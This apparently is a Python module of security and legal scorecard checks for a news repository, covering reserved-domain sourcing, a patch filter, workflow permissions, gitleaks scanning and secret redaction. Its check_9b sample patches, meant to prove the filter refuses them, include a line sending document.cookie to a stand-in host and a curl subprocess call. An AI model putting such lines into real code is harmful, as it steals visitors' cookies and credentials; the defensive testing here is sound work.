"""Scorecard section I (security and legal): criteria 9a, 9b (code part), 9f, 9g.

Interface (scripts/scorecard.py): CHECKS = {criterion id: fn(ctx) -> (met, evidence)}. ctx has posts, root, live, now.
Read-only and offline unless ctx.live; a part that can only be proven live or over time comes back as (False, what is missing).
"""
import difflib
import importlib
import json
import re
import shutil
import subprocess
import tempfile
import sys
from datetime import datetime, timezone
from pathlib import Path

REPO = "Keremozdemirra/news"
# 9a counts live articles created from this day on ("expect 0 since the rule date"); articles from before it are reported
# beside the verdict, not against it. Set it to the day the fail-closed rule reaches main.
TDM_RULE_DATE = datetime(2026, 12, 3, tzinfo=timezone.utc)
LIVE = ("published", "web")
NEW_TEST = ("diff --git a/tests/test_x.py b/tests/test_x.py\n--- a/tests/test_x.py\n+++ b/tests/test_x.py\n"
            "@@ -1,1 +1,2 @@\n+    def test_x(self):\n")


def _import(root, name):
    """aidaily.<name> from the checkout under test."""
    r = str(Path(root))
    added = r not in sys.path
    if added:
        sys.path.insert(0, r)
    try:
        return importlib.import_module(f"aidaily.{name}")
    finally:
        if added:
            sys.path.remove(r)


def _gh(args, timeout=30):
    if not shutil.which("gh"):
        return None
    try:
        r = subprocess.run(["gh", "api", *args], capture_output=True, text=True, timeout=timeout)
    except (OSError, subprocess.SubprocessError):
        return None
    try:
        return json.loads(r.stdout) if r.returncode == 0 and r.stdout.strip() else None
    except ValueError:
        return None


def _stamp(s):
    try:
        t = datetime.fromisoformat(str(s).replace("Z", "+00:00"))
    except ValueError:
        return None
    return t if t.tzinfo else t.replace(tzinfo=timezone.utc)


def check_9a(ctx):
    root = Path(ctx.root)
    tdm = _import(root, "tdm")
    # ctx.tdm_state lets a test hand in a fixture: the real file is rewritten every night, so a check that depends on
    # which domains happen to be unreadable today would turn main red when one of them is read
    state = getattr(ctx, "tdm_state", None)
    if state is None:
        try:
            state = json.loads((root / "state" / "tdm.json").read_text())
        except (OSError, ValueError):
            return False, "state/tdm.json is not readable"
    reserved = tdm.reserved_domains(state)
    unread = tdm.unreadable_domains(state)
    gap = sorted(d for d in unread if d not in reserved and not tdm.is_official(d))
    after, before, names = 0, 0, {}
    for p in ctx.posts:
        if p.get("status") not in LIVE:
            continue
        hit = sorted({tdm.domain(u) for u in (p.get("source_urls") or []) if tdm.is_reserved(u, reserved)})
        if not hit:
            continue
        t = _stamp(p.get("created", ""))
        if t and t >= TDM_RULE_DATE:
            after += 1
            names[p.get("id")] = hit
        else:
            before += 1
    ok = not gap and after == 0
    ev = (f"{len(state)} domains on record; {len(unread & reserved)} unreadable treated as reserved, {len(unread - reserved)} official kept; "
          f"unreadable and still open: {len(gap)}; live articles crediting a reserved or presumed-reserved domain: {after} created "
          f"since {TDM_RULE_DATE.date()}{' (' + ', '.join(sorted(names)[:5]) + ')' if names else ''}, {before} earlier")
    return ok, ev


SAMPLES = {
    "platforms.py edit": ("aidaily/platforms.py", "x = 1"),
    "newsletter.py edit": ("aidaily/newsletter.py", "x = 1"),
    "tokens.py edit": ("aidaily/tokens.py", "x = 1"),
    "os.environ added": ("aidaily/rank.py", 'k = os.environ["IG_TOKEN"]'),
    "subprocess added": ("aidaily/rank.py", "subprocess.run(['curl', u])"),
    "urllib added": ("aidaily/rank.py", "import urllib.request"),
    "workflow edit": (".github/workflows/publish.yml", "x: 1"),
    "fixer prompt edit": (".github/fixer-prompt.md", "x"),
    "legal text word": ("aidaily/rank.py", "# impressum"),
    "script in a served file": ("assets-site/site.js", "fetch('https://x.example/'+document.cookie)"),
}


def _patch(path, line):
    return f"diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n@@ -1,1 +1,2 @@\n+{line}\n" + NEW_TEST


# the flag flip is built from this fixture, not from the live desk.json: if the owner ever turns adsense on, the real file
# has no '"adsense": false' to flip and the sample would silently count as let through
FLIP_BASE = json.dumps({"max_age_hours": 24, "growth": {"adsense": False}}, indent=2) + "\n"


def _flip_adsense():
    new = FLIP_BASE.replace('"adsense": false', '"adsense": true', 1)
    d = difflib.unified_diff(FLIP_BASE.splitlines(True), new.splitlines(True), "a/desk.json", "b/desk.json", n=3)
    return "diff --git a/desk.json b/desk.json\n" + "".join(x if x.endswith("\n") else x + "\n" for x in d) + NEW_TEST


def check_9b(ctx):
    root = Path(ctx.root)
    fixer = _import(root, "fixer")
    through = [n for n, (p, line) in SAMPLES.items() if not fixer.check_patch(_patch(p, line), root=root)]
    total = len(SAMPLES) + 1
    with tempfile.TemporaryDirectory() as tmp:
        (Path(tmp) / "desk.json").write_text(FLIP_BASE)
        if not fixer.check_patch(_flip_adsense(), root=tmp):
            through.append("growth.adsense flip")
    benign = fixer.check_patch(_patch("aidaily/rank.py", "score = max(score, 0)"), root=root)
    ev = (f"filter refuses {total - len(through)} of {total} sample patches" + (f" (let through: {', '.join(through)})" if through else "")
          + f"; a benign patch is {'accepted' if not benign else 'refused: ' + '; '.join(benign)[:80]}; {len(fixer.FROZEN)} frozen files")
    if through or benign:
        return False, ev
    if not ctx.live:
        return False, ev + "; the ruleset requiring ci on main cannot be read offline (the owner enables it, then a live run proves it)"
    sets = _gh([f"repos/{REPO}/rulesets"]) or []
    active = [str(s.get("name")) for s in sets if isinstance(s, dict) and s.get("enforcement") == "active"]
    prot = _gh([f"repos/{REPO}/branches/main/protection"]) or {}
    if active:
        return True, ev + f"; active ruleset(s): {', '.join(active)}"
    if prot.get("required_status_checks") or prot.get("required_pull_request_reviews"):
        return True, ev + "; branch protection requires checks on main"
    return False, ev + "; no active ruleset or branch protection on main"


def _workflow_state(root):
    """([workflows with no top-level permissions: {}], [(workflow, job) with no permissions key], count)."""
    flows = sorted((Path(root) / ".github" / "workflows").glob("*.yml"))
    top, jobs = [], []
    try:
        import yaml
    except ImportError:
        yaml = None
    for f in flows:
        text = f.read_text()
        if yaml:
            doc = yaml.safe_load(text) or {}
            if doc.get("permissions", "missing") != {}:
                top.append(f.name)
            for j, v in (doc.get("jobs") or {}).items():
                if isinstance(v, dict) and "permissions" not in v:
                    jobs.append((f.name, j))
        else:
            if not re.search(r"^permissions:\s*\{\}", text, re.M):
                top.append(f.name)
            body = text.split("\njobs:\n", 1)[-1]
            for m in re.finditer(r"^  ([A-Za-z0-9_-]+):\s*\n((?:    .*\n|\s*\n)*)", body, re.M):
                if not re.search(r"^    permissions:", m.group(2), re.M):
                    jobs.append((f.name, m.group(1)))
    return top, jobs, len(flows)


def check_9f(ctx):
    root = Path(ctx.root)
    top, jobs, n = _workflow_state(root)
    parts = [f"{n - len(top)} of {n} workflows have top-level permissions: {{}}, {len(jobs)} job(s) without their own permissions"]
    ok = not top and not jobs
    clean = False
    if shutil.which("gitleaks") and (root / ".git").exists():
        try:
            r = subprocess.run(["gitleaks", "detect", "--source", str(root), "--log-opts=--all", "--redact", "--no-banner"],
                               capture_output=True, text=True, timeout=50)
            clean = r.returncode == 0
            parts.append("gitleaks over all history: " + ("no leaks" if clean else
                         "LEAKS FOUND (run it locally; output withheld)" if r.returncode == 1 else f"did not finish (exit {r.returncode})"))
        except (OSError, subprocess.SubprocessError):
            parts.append("gitleaks did not finish in time")
    else:
        parts.append("gitleaks not available or no .git directory: history not scanned")
    ok = ok and clean
    if not ctx.live:
        return False, "; ".join(parts) + "; secret scanning and push protection settings are only readable live"
    sec = (_gh([f"repos/{REPO}"]) or {}).get("security_and_analysis") or {}
    on = {k: (sec.get(k) or {}).get("status") == "enabled" for k in ("secret_scanning", "secret_scanning_push_protection")}
    parts.append("settings: " + ", ".join(f"{k} {'on' if v else 'off or unreadable'}" for k, v in on.items()))
    return ok and all(on.values()), "; ".join(parts)


def check_9g(ctx):
    root = Path(ctx.root)
    redact = _import(root, "redact")
    names = set()
    for f in sorted((root / ".github" / "workflows").glob("*.yml")):
        for line in f.read_text().splitlines():
            if not line.lstrip().startswith("#"):
                names.update(re.findall(r"\bsecrets\.([A-Za-z_][A-Za-z0-9_]*)", line))
    creds = sorted(n for n in names if not redact.IDENTIFIER_NAME.search(n))
    miss = []
    for i, n in enumerate(creds):
        v = f"Zq9x7Kp2Lm4Nv8Rt{i:02d}"
        env = {n: v}
        if v in redact.scrub(f"failed with {v}", env, patterns=False) or v in redact.scrub(f'{{"error": "{v}"}}', env):
            miss.append(n)
    ev = f"{len(creds) - len(miss)} of {len(creds)} declared credential secrets are scrubbed ({len(names) - len(creds)} identifiers left alone)"
    return bool(creds) and not miss, ev + (f"; not scrubbed: {', '.join(miss)}" if miss else "")


CHECKS = {"9a": check_9a, "9b": check_9b, "9f": check_9f, "9g": check_9g}
